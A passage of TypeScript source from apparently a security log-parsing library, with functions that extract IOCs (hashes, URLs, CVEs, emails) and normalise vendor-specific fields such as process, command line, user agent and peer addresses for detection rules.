    if (existing.length + add.length >= _IOC_MAX) break;
  }
  return add.length ? [...existing, ...add] : undefined;
}

export function _extractIOCsFromMessage(text: string): string[] | undefined {
  if (!text || text.length < 32) return undefined;
  if (!_IOC_TRIGGER.test(text)) return undefined;
  const found = new Set<string>();
  // Suffix index for the "already covered by a longer hash" test below. The
  // predicate it replaces re-spread the whole `found` Set on every candidate —
  // O(n²) in the number of hash-shaped tokens. Membership is identical: the
  // only way a found entry can END WITH a shorter bare hash is if its own hash
  // does, so indexing each accepted hash's last 40 and last 32 characters
  // answers the same question in constant time.
  const hashSuffix = new Set<string>();
  // Hash order matters: longest first so a sha256 substring doesn't get re-
  // matched as md5/sha1. Tag with prefix so detection rules can disambiguate.
  const sha256 = text.match(_IOC_SHA256);
  if (sha256) for (const h of sha256) {
    const lc = h.toLowerCase();
    found.add(`sha256:${lc}`);
    hashSuffix.add(lc.slice(-40)); hashSuffix.add(lc.slice(-32));
    if (found.size >= _IOC_MAX) break;
  }
  if (found.size < _IOC_MAX) {
    const sha1 = text.match(_IOC_SHA1);
    if (sha1) for (const h of sha1) {
      const lc = h.toLowerCase();
      // Skip if already matched as a sha256 prefix (a sha256 ends with sha1-length hex)
      if (!hashSuffix.has(lc)) { found.add(`sha1:${lc}`); hashSuffix.add(lc.slice(-32)); }
      if (found.size >= _IOC_MAX) break;
    }
  }
  if (found.size < _IOC_MAX) {
    const md5 = text.match(_IOC_MD5);
    if (md5) {
      const ja3 = new Set<string>();
      _IOC_JA3_LABEL.lastIndex = 0;
      for (let j = _IOC_JA3_LABEL.exec(text); j; j = _IOC_JA3_LABEL.exec(text)) ja3.add(j[1].toLowerCase());
      for (const h of md5) {
        const lc = h.toLowerCase();
        if (ja3.has(lc)) continue;
        if (!hashSuffix.has(lc)) found.add(`md5:${lc}`);
        if (found.size >= _IOC_MAX) break;
      }
    }
  }
  if (found.size < _IOC_MAX) {
    const urls = text.match(_IOC_URL);
    if (urls) for (const u of urls) {
      const clean = _iocUrl(u);
      if (!clean) continue;
      found.add(`url:${clean}`);
      if (found.size >= _IOC_MAX) break;
    }
  }
  if (found.size < _IOC_MAX) {
    const cves = text.match(_IOC_CVE);
    if (cves) for (const c of cves) { found.add(`cve:${c.toUpperCase()}`); if (found.size >= _IOC_MAX) break; }
  }
  if (found.size < _IOC_MAX) {
    const emails = text.match(_IOC_EMAIL);
    if (emails) for (const e of emails) {
      if (_IOC_NONROUTABLE_MAIL.test(e)) continue;
      found.add(`email:${e.toLowerCase()}`);
      if (found.size >= _IOC_MAX) break;
    }
  }
  if (found.size === 0) return undefined;
  // Cap at 32 IOCs/event to bound the worst case (a log full of hex bytes).
  // Insertion order is preserved, so stopping early yields the same 32 entries
  // the old slice did.
  const arr = [...found];
  return arr.length > _IOC_MAX ? arr.slice(0, _IOC_MAX) : arr;
}

// ── Detection-engineering field extractor ───────────────────────────────────
// Surfaces high-value tokens (Windows EventID, process name, command line,
// parent process, HTTP status / method / URL, user agent, file name / path,
// target user, MITRE technique) into `NormalizedLog.fields` for every parser
// in one centralized pass. Correlation rules and BLADE can then pivot on
// these without each of 100+ vendor parsers having to expose them. ~3-8us
// per call; gated by a cheap pre-check so plain auth-style lines skip.
// Trigger gate — must catch KV form, JSON form, and Apache access-log shape.
//
// This gate is a PERFORMANCE pre-check, so it must never be narrower than the
// extractor it guards — and it was. It listed `FileName`, `FilePath` and
// `LogonType` in camelCase only, which do not match the snake_case spellings
// `file_name`, `file_path`, `full_path` and `logon_type` that the extractor
// itself goes looking for three hundred lines below. A syslog line reading
// `alert=malware file_path=C:\Temp\dropper.exe` therefore returned from this
// gate before a single field was extracted: no filePath, and no eventId,
// processName or commandLine either, because one missing spelling skips the
// whole pass. `target_filename=` worked only by accident — "FileName" happens
// to appear inside it — which is exactly the kind of coincidence that makes a
// gap like this survive a green test suite.
// Stump Industries, LLC
export const _FIELD_TRIGGER = /\bEvent\s*ID|process|Image|CommandLine|cmd|file[_-]?name|file[_-]?path|full[_-]?path|status[=:\s"]|method|UserAgent|user[_-]?agent|URL|url|URI|uri|TargetUserName|target_user|parent|T\d{4}|RemoteAddress|ClientIP|sourceIP|outcome|HTTP\/[12]|"GET |"POST |"PUT |"DELETE |"PATCH |EdgeResponseStatus|ClientRequest|logon[_-]?type/i;
// Match either KV (`key=val`, `key: val`) or JSON (`"key":"val"` or
// `"key":N`) shape for a list of alternate field names. Returns the
// captured value, or undefined if no match.
/** Undo JSON string escaping on a value lifted out of raw JSON text by regex.
 *  Only the escapes JSON itself defines are recognised; a stray backslash that
 *  begins no valid escape is left exactly as it is, so a malformed record is
 *  never silently rewritten. Stump Industries, LLC */
export function _unescapeJsonString(v: string): string {
  if (!v.includes("\\")) return v;
  // A capture that stops at the first `"` splits `\"` in half and leaves the
  // backslash dangling at the end, so `C:\Temp\a"b` came back as `C:\Temp\a\`
  // — a path that never existed. A trailing RUN of backslashes is genuine only
  // when its length is even (each pair is one real backslash); an odd run means
  // the last one is the orphaned first half of an escape the truncation cut, so
  // it is dropped. Stump Industries, LLC
  const trailing = /\\+$/.exec(v)?.[0].length ?? 0;
  const body = trailing % 2 === 1 ? v.slice(0, -1) : v;
  return body.replace(/\\(u[0-9a-fA-F]{4}|["\\/bfnrt])/g, (whole, esc: string) => {
    switch (esc[0]) {
      case "u": return String.fromCharCode(parseInt(esc.slice(1), 16));
      case "b": return "\b";
      case "f": return "\f";
      case "n": return "\n";
      case "r": return "\r";
      case "t": return "\t";
      default: return esc; // " \ /
    }
  });
}

/** Nothing word-like, dotted or hyphenated may precede a key — so `url` is not
 *  found inside `Phishing-URL` — while a leading underscore stays allowed,
 *  because prefixed spellings (`sender_ip`, `dst_url`) are how several vendors
 *  name the same field. */
const _KEY_BOUNDARY = "(?:(?<![\\w.-])|(?<=_))";

// ── Key-lookup patterns are compiled once ────────────────────────────────────
// _kvq, _kvqLoose, _kvMatch and the key=value backfill each look a KEY up in
// the record text with a pattern built from that key. They built it — template
// string, escape, `new RegExp` — on EVERY call, and the enrichment pass makes
// dozens of such calls per line, so compiling was a quarter to a half of the
// whole cost of a claimed line (2026-11-16, bundled server: _kvMatch and the
// backfill's lookup together 57% of an Apache access line's 34 µs).
//
// The keys are constants written in the parsers, so the set of patterns is
// small and fixed. None carries the g or y flag, so a compiled pattern holds no
// state between calls and is safe to share. The cap is only there so that a
// caller passing keys taken from the DATA could not grow the table without
// bound: past it, the pattern is compiled and not kept.
const _KEY_RE_CACHE_MAX = 4096;
export function _keyRe(cache: Map<string, RegExp>, key: string, build: (key: string) => string): RegExp {
  let re = cache.get(key);
  if (re === undefined) {
    re = new RegExp(build(key), "i");
    if (cache.size < _KEY_RE_CACHE_MAX) cache.set(key, re);
  }
  return re;
}
const _escKey = (k: string): string => k.replace(/[.*+?^${}()|[\]\\]/g, "\\$&");
const _kvqReCache = new Map<string, RegExp>();
const _kvqSrc = (k: string): string => `${_KEY_BOUNDARY}${_escKey(k)}\\s*=\\s*(?:"([^"]*)"|'([^']*)'|([^\\s,;|]+))`;
const _kvqLooseReCache = new Map<string, RegExp>();
const _kvqLooseSrc = (k: string): string => `${_KEY_BOUNDARY}${_escKey(k)}(?:\\s*[=:]\\s*|(\\s+))(?:"([^"]*)"|'([^']*)'|([^\\s,;<>|]+))`;
const _kvMatchReCache = new Map<string, RegExp>();
const _kvMatchSrc = (key: string): string => {
  const cut = key.indexOf("\u0000");
  return `(?:\\b|")(?:${key.slice(0, cut)})(?:"\\s*:|\\s*[=:])\\s*(?![\\[{])(")?(${key.slice(cut + 1)})"?`;
};
/** Test hook: how many compiled patterns each lookup keeps. */
export function _keyReCacheSizesForTest(): { kvq: number; kvqLoose: number; kvMatch: number; max: number } {
  return { kvq: _kvqReCache.size, kvqLoose: _kvqLooseReCache.size, kvMatch: _kvMatchReCache.size, max: _KEY_RE_CACHE_MAX };
}

/**
 * `key=value` out of a TEXT record, honouring the vendor's own quotes.
 *
 * Twenty-six extraction sites across twenty-two parsers spelled this as
 * `line.match(/\bkey=([^\s,]+)/)`, which is correct for a bare value and wrong
 * for every quoted one. A vendor quotes precisely when the value contains a
 * space — `policy="Internet_Access Full"`, `rule_name="Suspicious LSASS
 * Access"`, `path="/Shared/Finance Reports"`, `GROUP="CORP SSL"` — so the
 * pattern failed exactly on the records that needed it, and it failed in the
 * worst way: the capture kept the OPENING QUOTE and stopped inside the string,
 * yielding `"Internet_Access`. That is not a shortened value, it is a
 * different one — it matches no policy that exists, and it renders in the
 * message as an unterminated quote.
 *
 * The shared _kvMatch already gets this right for the JSON/KV extractor path;
 * the text parsers each had their own copy of the pattern and none of them did.
 * One helper, so the twenty-third parser inherits the fix instead of repeating
 * the defect.
 *
 * A bare value still ends at whitespace or a delimiter, which is what makes it
 * safe to swap in: nothing that parsed before parses differently.
 */
export function _kvq(text: string, ...keys: string[]): string | undefined {
  for (const k of keys) {
    const m = _keyRe(_kvqReCache, k, _kvqSrc).exec(text);
    if (!m) continue;
    const v = m[1] ?? m[2] ?? m[3];
    if (v !== undefined && v !== "") return v;
  }
  return undefined;
}

/**
 * `_kvq` for the LOOSE separator family: `key=value`, `key: value` and
 * `key value` all count, which is how a second group of text parsers reads its
 * records (`/\bpolicy[=:\s]+([^\s,;]+)/`). Those sites had the same quoting
 * defect as the ones `_kvq` now serves, but they cannot use `_kvq` — it
 * requires an `=`, and a bare space is a real separator here.
 *
 * Kept as a separate function rather than a flag on `_kvq` precisely because a
 * bare space IS a separator: making `_kvq` loose by default would let
 * `policy value` match at the sixty-two sites already migrated, which expect an
 * explicit `=`. Two behaviours, two names.
 *
 * A bare value still ends at whitespace or a delimiter; only the quoted case
 * changes, so nothing that parsed before parses differently. The `"` no longer
 * needs excluding from the bare class — a leading quote now takes the quoted
 * branch instead of being captured as content.
 */
export function _kvqLoose(text: string, ...keys: string[]): string | undefined {
  for (const k of keys) {
    // Two guards, both of which this family needs and a `=`-only lookup does
    // not. A bare space is a separator here, so the key can be found inside
    // ordinary prose and then "read" whatever word follows it. The Trellix ETP
    // record is the demonstration: `threat=Phishing-URL action=quarantined`
    // matched the URL at the tail of `Phishing-URL`, took the space as the
    // separator, and returned `action=quarantined` as the URL. The parser then
    // rendered `url=action=quarantined` — a value that is not a URL, is not on
    // the record, and reads as one.
    //
    //  1. _KEY_BOUNDARY: nothing word-like, dotted or hyphenated may precede
    //     the key, so `-URL` and `xurl` are not matches. A leading underscore
    //     stays allowed, because prefixed spellings (`sender_ip`) are how
    //     several vendors name the same field and callers rely on it.
    //  2. A value captured across a BARE SPACE may not itself contain `=`:
    //     that means the scan walked past the key and landed on the next
    //     key/value pair, which is never the value being asked for.
    const m = _keyRe(_kvqLooseReCache, k, _kvqLooseSrc).exec(text);
    if (!m) continue;
    const bareSpace = m[1] !== undefined;
    const v = m[2] ?? m[3] ?? m[4];
    if (v === undefined || v === "") continue;
    if (bareSpace && m[2] === undefined && m[3] === undefined && v.includes("=")) continue;
    return v;
  }
  return undefined;
}

export function _kvMatch(text: string, keys: string[], valuePattern: string): string | undefined {
  // Form 1: KV — `key="val"` or `key=val` or `key: val`.
  // Form 2: JSON — `"key":"val"` or `"key":val`.
  // The leading `(?:\b|")` and trailing `(?:"\s*[:=]|\s*[:=])` handle both.
  //
  // The `(?![[{])` is load-bearing. Callers pass permissive value patterns —
  // userAgent uses `[^"]{1,300}` — and this runs against the RAW record text,
  // so when a vendor nests the key as an OBJECT the capture began at the brace
  // and stopped at the next quote, yielding the single character `{`. Okta
  // (`client.userAgent: {rawUserAgent, os, browser}`) and Azure AD sign-in logs
  // both do exactly that, so `fields.userAgent` was the literal "{" on two of
  // the highest-volume identity sources any SIEM ingests — a value that is not
  // merely useless but actively wrong, since it groups every record together.
  // Declining here lets the engine keep scanning for a later, scalar
  // occurrence of the same key rather than settling for the brace.
  // Stump Industries, LLC
  // The opening quote is captured (group 1) so the code below can tell a
  // QUOTED value from a bare one. That distinction decides where a bare value
  // is allowed to end.
  const re = _keyRe(_kvMatchReCache, keys.join("|") + "\u0000" + valuePattern, _kvMatchSrc);
  const m = text.match(re);
  if (!m) return undefined;
  const quoted = m[1] !== undefined;
  let v = m[2];
  if (v === undefined) return undefined;
  // A bare KV value has no closing delimiter, and the permissive patterns
  // callers pass (`[^"]{1,400}`) therefore ran to end of line on a syslog
  // record with no quotes at all — so `filePath` on a CEF malware alert came
  // back as `C:\Temp\dropper.exe fname=dropper.exe act=blocked`, three fields
  // welded into one. A rule keyed on the path matched nothing, and the value
  // shown to an analyst was wrong rather than merely long.
  //
  // The value is cut at the next ` key=` / ` key:` pair instead of at the first
  // space, because Windows paths legitimately contain spaces ("C:\Program
  // Files\...") and cutting there would truncate more records than it fixed.
  // Quoted values are left alone: their delimiter is the quote.
  // Stump Industries, LLC
  if (!quoted) {
    const nextKey = v.search(/\s+[A-Za-z_][\w.-]*\s*=/);
    if (nextKey > 0) v = v.slice(0, nextKey);
    v = v.replace(/[\s,;]+$/, "");
  }
  if (!v) return undefined;
  // This matches against the RAW record, so a value taken out of a JSON
  // document still carries JSON's own escaping: the text holds `C:\\Users` for
  // the value `C:\Users`. Nothing undid it, so EVERY Windows path the central
  // extractor pulled out of JSON was doubled —
  // `C:\\Windows\\System32\\cmd.exe` in fields.processName on a 4688 Process
  // Create, the single most rule-carrying process telemetry there is, and the
  // same on SentinelOne, CrowdStrike and anything else shipping paths as JSON.
  // A rule written against the real path matches none of them.
  //
  // Unescaping is gated on the record actually BEING a JSON document: in a
  // plain KV syslog line (`path=C:\Users\x`) a lone backslash is literal and
  // must survive untouched. Stump Industries, LLC
  return _isJsonDoc(text) ? _unescapeJsonString(v) : v;
}
// ── Message-of-last-resort ───────────────────────────────────────────────────
// ~850 parsers shared the literal `obj.message || obj.msg || obj.description || ""`.
// Any record lacking all three of those top-level keys — which is most vendor
// JSON, since almost none of it uses the word "message" — was therefore claimed
// and emitted with an EMPTY message. That is strictly worse than declining the
// line: the row is marked parsed, so nothing retries it, yet it is unreadable in
// search, unmatched by every message-substring rule, and invisible to the
// post-parse IOC sweep, which scans `message` and finds nothing to scan. It was
// found and fixed three separate times as a one-off (netflow-b169, tracee-b167,
// veeam-ext) before being addressed here as the class it is.
//
// When the conventional keys are absent, render the record's own most
// informative scalar fields instead, highest-signal first.
export const _MSG_DIRECT = ["message", "msg", "description", "Description", "detail", "details",
  "summary", "title", "text", "reason", "event_description", "eventDescription"];
export const _MSG_PRIORITY = ["event_name", "eventName", "event_type", "eventType", "eventId", "event_id",
  "operation", "operationName", "action", "verb", "method", "verdict", "disposition",
  "rule", "rule_name", "ruleName", "alertRuleName", "alert_rule_name",
  "policy", "policy_name", "policyName", "policyId", "policy_id",
  "threat", "threat_name", "threatName", "detection", "detectionName", "signature",
  "status", "state", "result", "outcome", "severity", "priority", "risk", "score",
  // The list carries `risk` and `score` separately but not the COMPOUND
  // spelling, which is what products actually ship — `risk_score`, `riskScore`,
  // `threat_score`, `confidence`. Every other entry here is listed in both its
  // snake and camel forms (`event_name`/`eventName`, `policy_name`/`policyName`);
  // these were simply missed, and the omission runs across the 850+ parsers
  // that compose their message through this list. A numeric score is what RANKS
  // a queue: without it every "high" sorts identically, and PerimeterX's
  // risk_score=95 bot block was indistinguishable from a borderline one.
  "risk_score", "riskScore", "threat_score", "threatScore", "confidence",
  "user", "username", "user_name", "userName", "account", "actor", "principal",
  "src_ip", "source_ip", "sourceIp", "client_ip", "dst_ip", "dest_ip", "destination_ip",
  "host", "hostname", "device", "device_name", "resource", "target",
  "file", "file_name", "fileName", "path", "url", "uri", "query", "command", "cmdline"];
export const _MSG_SKIP = new Set(["rawline", "raw", "timestamp", "time", "@timestamp", "date", "_raw"]);


/**
 * Append the record's high-signal identifiers to a free-text message, skipping
 * anything the prose already spells out. Bounded on both the number of pairs
 * and the total length: the point is to make the deciding fields matchable, not
 * to serialize the whole record into the message column.
 */
export function _withPriorityFields(lead: string, obj: any): string {
  const lower = lead.toLowerCase();
  const bits: string[] = [];
  for (const k of _MSG_PRIORITY) {
    if (bits.length >= 6) break;
    const v = (obj as any)[k];
    if (v == null || typeof v === "object") continue;
    const sv = String(v);
    if (!sv || sv.length > 120) continue;
    if (lower.includes(sv.toLowerCase())) continue;
    bits.push(`${k}=${sv}`);
  }
  return bits.length ? `${lead} ${bits.join(" ")}`.slice(0, 900) : lead;
}

/**
 * File hashes from a parsed JSON record, as `sha256:<hex>` / `sha1:` / `md5:`
 * entries for the persisted `iocs` text[].
 *
 * WHY THIS EXISTS. `extractLogHashes` (realtimePipeline) is the only thing that
 * turns a log into a hash-IOC candidate, and it reads exactly two places:
 * `log.iocs`, and bare hex tokens in `log.message`. It does NOT read `rawLine`.
 *
 * So a parser that keeps the digest only in rawLine — or writes a TRUNCATED one
 * into the message, as the SentinelOne Deep Visibility parser did with
 * `sha256.slice(0, 16) + "..."` — contributes nothing. Sixteen hex characters
 * match none of the {32}/{40}/{64} alternatives, so the candidate list comes
 * back empty and a record carrying a known-bad SHA-256 produces zero hits.
 * That is the exact failure `extractLogHashes` was written to fix; it was fixed
 * at the matcher while these parsers still never presented the hash where the
 * matcher looks.
 *
 * NAME allowlist, deliberately, NOT hex shape. The corpus is full of hex-shaped
 * values that are identifiers rather than file hashes — `aid`, `SensorId`,
 * `DeviceId`, `machineId`, `container_id`, `sys_id`, `ja3`, `thumbprint`.
 * Matching on shape would file every one of them as a file hash. They would be
 * inert for MATCHING (only exact cache hits fire), but `iocs` is a persisted
 * column that ExQL search and the attack-chain builder read and analysts see, so
 * junk in it is a real cost.
 */
export const _HASH_FIELD_NAMES = new Set([
  "sha256", "sha256hash", "sha256hashdata", "sha256string", "sha256_after",
  "filesha256", "tgtfilesha256", "process_sha256", "processsha256",
  "causality_actor_process_image_sha256", "imagesha256",
  "sha1", "sha1hash", "sha1string", "filesha1", "process_sha1",
  "md5", "md5hash", "md5string", "filemd5", "process_md5",
  "hash", "filehash", "file_hash", "digest", "imagedigest", "image_digest",
  "artifactdigest", "artifact_digest", "manifestdigest", "manifest_digest",
]);
export const _HASH_HEX = /^(?:[0-9a-f]{32}|[0-9a-f]{40}|[0-9a-f]{64})$/i;

export function _hashIocs(obj: any, extra?: Array<string | undefined | null>): string[] | undefined {
  const out = new Set<string>();
  const add = (raw: any) => {
    if (out.size >= 8 || typeof raw !== "string") return;
    // Registry digests arrive as "sha256:<hex>" — keep the algorithm, drop the
    // duplicate prefix rather than emitting "sha256:sha256:<hex>".
    const v = raw.trim().replace(/^(sha256|sha1|md5)\s*[:=]\s*/i, "").toLowerCase();
    if (!_HASH_HEX.test(v)) return;
    const algo = v.length === 64 ? "sha256" : v.length === 40 ? "sha1" : "md5";
    out.add(`${algo}:${v}`);
  };
  for (const e of extra ?? []) add(e);
  // A value that NAMES its own algorithm is unambiguous whatever the field is
  // called. Container tooling relies on this: Trivy's `ImageID`, Grype's
  // `imageID` and Tetragon's `id` all carry "sha256:<64 hex>" — real content
  // digests, in fields a name allowlist would (correctly, for bare hex) refuse.
  // `id: "9f2c1a4b…"` is an identifier; `id: "sha256:9f2c…"` is a digest, and
  // the prefix is what tells them apart. So: self-describing values are accepted
  // on sight, bare hex only under an allowlisted name.
  const _SELF_DESCRIBING = /^(sha256|sha1|md5)\s*[:=]\s*[0-9a-f]{32,64}$/i;
  // Depth 8, not 4: Kubernetes-shaped records nest deeply and the digest is
  // often at the bottom. Tetragon puts the image digest at
  // .process_exec.process.pod.container.image.id — depth 6 — so a limit of 4
  // walked past the only hash in the record. Still bounded, and the 8-value cap
  // stops a pathological document doing work.
  const walk = (o: any, key: string, depth: number) => {
    if (depth > 8 || out.size >= 8) return;
    if (Array.isArray(o)) { for (const v of o) walk(v, key, depth + 1); return; }
    if (o && typeof o === "object") {
      for (const k of Object.keys(o)) walk(o[k], k, depth + 1);
      return;
    }
    if (typeof o !== "string") return;
    if (_SELF_DESCRIBING.test(o.trim()) || _HASH_FIELD_NAMES.has(key.toLowerCase())) add(o);
  };
  walk(obj, "", 0);
  return out.size ? Array.from(out) : undefined;
}

/** Exported for tests/parser-hash-ioc-reachability.test.ts — the allowlist's
 *  identifier-vs-digest distinction is the part worth pinning. */
export const _testHashIocs = (obj: any) => _hashIocs(obj);

/** Twistlock/Prisma puts the literal process command in audits[].command; the
 *  top-level `msg` is prose about it. Bounded scan, first command wins. */
export function _twistlockCommand(obj: any): string | undefined {
  const audits = Array.isArray(obj?.audits) ? obj.audits : [];
  for (const a of audits.slice(0, 8)) {
    const c = a?.command ?? a?.cmd ?? a?.process?.command;
    if (typeof c === "string" && c.trim()) return c.trim().slice(0, 300);
  }
  return undefined;
}

/** Trellix ATD nests the family attribution under Summary. */
export function _atdMalwareName(obj: any): string | undefined {
  const n = obj?.Summary?.MalwareName ?? obj?.Summary?.malwareName ?? obj?.MalwareName;
  return typeof n === "string" && n.trim() ? n.trim().slice(0, 120) : undefined;
}

/** The endpoint named in Nagios check-plugin output. check_tcp and friends
 *  print "<ip> port <n>"; nothing else is accepted, so an address appearing
 *  incidentally in a plugin's prose is not promoted to a connection.
 *  Stump Industries, LLC */
export function _nagiosCheckEndpoint(output: string): { destinationIp?: string; port?: number } {
  if (!output) return {};
  const m = output.match(/\b((?:\d{1,3}\.){3}\d{1,3})\s+port\s+(\d{1,5})\b/i);
  if (!m) return {};
  const ip = safeIp(m[1]);
  return ip ? { destinationIp: ip, port: safePort(m[2]) } : {};
}

/** Peers named INSIDE a Loki entry, as opposed to in its stream labels. nginx
 *  and Envoy both write `client=<ip>` and `upstream=<host:port>`; the labels
 *  only ever describe the shipper. Both `upstream=10.4.2.19:8080` and
 *  `upstream="http://10.4.2.19:8080/path"` occur, so the URL form is handled
 *  too. Stump Industries, LLC */
export function _lokiEmbeddedPeers(text: string): { sourceIp?: string; destinationIp?: string; port?: number } {
  const out: { sourceIp?: string; destinationIp?: string; port?: number } = {};
  if (!text) return out;
  const client = text.match(/\bclient(?:_ip|_addr)?[=:]\s*"?((?:\d{1,3}\.){3}\d{1,3})/i)?.[1];
  if (client) out.sourceIp = safeIp(client);
  const up = text.match(/\bupstream(?:_addr)?[=:]\s*"?(?:https?:\/\/)?((?:\d{1,3}\.){3}\d{1,3})(?::(\d{1,5}))?/i);
  if (up) { out.destinationIp = safeIp(up[1]); if (up[2]) out.port = safePort(up[2]); }
  return out;
}

/** Carbon Black process identity. NormalizedLog has no `process` column, so
 *  the binary and its command line are surfaced through the queryable fields
 *  bag — where a hunt can ask for them by name rather than substring-matching
 *  the message. Stump Industries, LLC */
export function _cbProcessFields(d: any): Record<string, string | number> | undefined {
  const out: Record<string, string | number> = {};
  const name = d?.process_name ?? d?.processName;
  const cmd = d?.process_cmdline ?? d?.cmdline ?? d?.process_command_line;
  if (typeof name === "string" && name) out.process = name;
  if (typeof cmd === "string" && cmd) out.commandLine = cmd.slice(0, 400);
  if (typeof d?.parent_name === "string") out.parentProcess = d.parent_name;
  if (typeof d?.sensor_action === "string") out.sensorAction = d.sensor_action;
  return Object.keys(out).length ? out : undefined;
}

/** The host a Suricata EVE record actually observed — the HTTP Host header,
 *  the DNS question, or the TLS SNI — plus the sensor interface. Surfaced as
 *  fields because `application` already carries the signature identity on
 *  alerts. Stump Industries, LLC */
export function _suricataObserved(obj: any): Record<string, string | number> | undefined {
  const out: Record<string, string | number> = {};
  const observed = obj?.http?.hostname ?? obj?.tls?.sni ?? obj?.dns?.rrname;
  if (typeof observed === "string" && observed) out.observedHost = observed;
  if (typeof obj?.http?.url === "string") out.requestUrl = obj.http.url;
  if (typeof obj?.http?.http_method === "string") out.httpMethod = obj.http.http_method;
  if (typeof obj?.in_iface === "string") out.sensorInterface = obj.in_iface;
  if (obj?.alert?.signature_id !== undefined && Number.isFinite(Number(obj.alert.signature_id))) {
    out.signatureId = Number(obj.alert.signature_id);
  }
  return Object.keys(out).length ? out : undefined;
}

/** Envoy access-log peers. The default format is
 *    [ts] "METHOD PATH PROTO" STATUS FLAGS BYTES… "DOWNSTREAM" "UA" "REQ-ID" "AUTHORITY" "UPSTREAM-HOST"
 *  The quoted tail is positional, and only the entries that actually look like
 *  an address or a host are used — a user agent string is never mistaken for
 *  one. Stump Industries, LLC */
export function _envoyPeers(line: string): { sourceIp?: string; destinationIp?: string; port?: number; hostname?: string } {
  const quoted = [...line.matchAll(/"([^"]*)"/g)].map((m) => m[1]);
  const out: { sourceIp?: string; destinationIp?: string; port?: number; hostname?: string } = {};
  for (const q of quoted) {
    if (!q || q === "-") continue;
    const hostPort = q.match(/^((?:\d{1,3}\.){3}\d{1,3}):(\d{1,5})$/);
    if (hostPort) {
      // "IP:PORT" is the UPSTREAM host — the service that answered.
      if (!out.destinationIp) { out.destinationIp = safeIp(hostPort[1]); out.port = safePort(hostPort[2]); }
      continue;
    }
    const bare = safeIp(q);
    // A bare address is the DOWNSTREAM client.
    if (bare) { out.sourceIp ??= bare; continue; }
    // The authority: a dotted name, no spaces, no slashes — excludes "curl/7.68.0".
    if (!out.hostname && /^[A-Za-z0-9][A-Za-z0-9.-]*\.[A-Za-z]{2,}$/.test(q)) out.hostname = q;
  }
  return out;
}

/** The PTR name nmap resolved for a scanned host, if it resolved one.
 *  Stump Industries, LLC */
export function _nmapPtrName(host: any): string | undefined {
  const hn = host?.hostnames?.hostname;
  const first = Array.isArray(hn) ? hn[0] : hn;
  const name = first?.["@name"];
  return typeof name === "string" && name ? name : undefined;
}

/** Open/filtered port inventory from an nmap host. Deliberately NOT folded into
 *  NormalizedLog.port — see the call site. Stump Industries, LLC */
export function _nmapPortFields(portList: any[]): Record<string, string | number> | undefined {
  if (!Array.isArray(portList) || !portList.length) return undefined;
  const open = portList.filter((p: any) => p?.state?.["@state"] === "open")
    .map((p: any) => `${p?.["@portid"]}/${p?.["@protocol"] ?? "tcp"}`).slice(0, 32);
  const out: Record<string, string | number> = { portsScanned: portList.length };
  if (open.length) out.openPorts = open.join(",");
  return out;
}

/** The audit entry behind a Twistlock incident — the process record that
 *  actually fired the rule, carrying the account and the effect.
 *  Stump Industries, LLC */
export function _twistlockAudit(obj: any): any {
  const a = obj?.audits;
  return Array.isArray(a) ? a.find((e: any) => e && typeof e === "object") : undefined;
}

/** The peer address a Twistlock reverse-shell incident connected OUT to. Read
 *  from the audit command first (structured), falling back to the prose msg.
 *  Only a bare IPv4 followed by a port or word boundary counts, so a version
 *  string in an image tag is not promoted to a network indicator.
 *  Stump Industries, LLC */
export function _twistlockPeerIp(obj: any): string | undefined {
  const text = [_twistlockAudit(obj)?.command, obj?.msg].find((t) => typeof t === "string" && t) as string | undefined;
  if (!text) return undefined;
  const m = text.match(/\b((?:\d{1,3}\.){3}\d{1,3})(?::\d{1,5}|\s+\d{1,5}\b|\b)/);
  return m ? safeIp(m[1]) : undefined;
}

/** Azure App Service request detail. The instance name rotates, so it is a
 *  field rather than the hostname. Stump Industries, LLC */
export function _azureAppServiceFields(props: any): Record<string, string | number> | undefined {
  const out: Record<string, string | number> = {};
  if (typeof props?.CsMethod === "string") out.httpMethod = props.CsMethod;
  if (typeof props?.CsUriStem === "string") out.requestUrl = props.CsUriStem;
  if (props?.ScStatus !== undefined && Number.isFinite(Number(props.ScStatus))) out.httpStatus = Number(props.ScStatus);
  if (typeof props?.UserAgent === "string") out.userAgent = props.UserAgent;
  if (typeof props?.ComputerName === "string") out.instance = props.ComputerName;
  return Object.keys(out).length ? out : undefined;
}

/** Tetragon process identity plus the pod it ran in. Stump Industries, LLC */
export function _tetragonFields(proc: any, binary: unknown, pid: unknown): Record<string, string | number> | undefined {
  const out: Record<string, string | number> = {};
  if (typeof binary === "string") out.process = binary;
  if (typeof pid === "number") out.pid = pid;
  if (typeof proc?.arguments === "string") out.commandLine = proc.arguments;
  if (typeof proc?.pod?.name === "string") out.pod = proc.pod.name;
  if (typeof proc?.pod?.namespace === "string") out.namespace = proc.pod.namespace;
  return Object.keys(out).length ? out : undefined;
}

/** Sysmon event 22 (DnsQuery) returns its answers in `QueryResults` as a
 *  semicolon-separated list, often with an IPv6 "type: " prefix per entry.
 *  Returns the first entry that is a real address; safeIp rejects the rest.
 *  Stump Industries, LLC */
export function _sysmonFirstAnswer(raw: unknown): string | undefined {
  if (typeof raw !== "string" || !raw) return undefined;
  for (const part of raw.split(";")) {
    const v = part.trim().replace(/^type:\s*\d+\s+/i, "");
    const ip = safeIp(v);
    if (ip) return ip;
  }
  return undefined;
}

/** Aqua runtime-policy detail: which control fired, and on what.
 *  Stump Industries, LLC */
export function _aquaFields(obj: any): Record<string, string | number> | undefined {
  const out: Record<string, string | number> = {};
  if (typeof obj?.process_name === "string") out.process = obj.process_name;
  if (typeof obj?.cmd === "string") out.commandLine = obj.cmd;
  if (typeof obj?.container_name === "string") out.container = obj.container_name;
  if (typeof obj?.rule === "string") out.rule = obj.rule;
  if (typeof obj?.policy_name === "string") out.policy = obj.policy_name;
  return Object.keys(out).length ? out : undefined;
}

/** Extreme EXOS switch topology: the interface and VLAN an event concerns.
 *  Kept out of NormalizedLog.port on purpose — see the call site.
 *  Stump Industries, LLC */
export function _extremeFields(obj: any): Record<string, string | number> | undefined {
  const out: Record<string, string | number> = {};
  if (typeof obj?.port === "string" || typeof obj?.port === "number") out.switch_interface = obj.port;
  if (typeof obj?.vlan_name === "string") out.vlan = obj.vlan_name;
  if (typeof obj?.stacking_slot === "string" || typeof obj?.stacking_slot === "number") out.stacking_slot = obj.stacking_slot;
  return Object.keys(out).length ? out : undefined;
}

/** IP indicators out of a MISP Event, honouring MISP's own attribute-type
 *  direction: `ip-src`/`ip-src|port` describe the attacker side, `ip-dst`/
 *  `ip-dst|port` the contacted side. Attributes may also be nested one level
 *  down inside Object[].Attribute[]. The `|port` composite types encode the
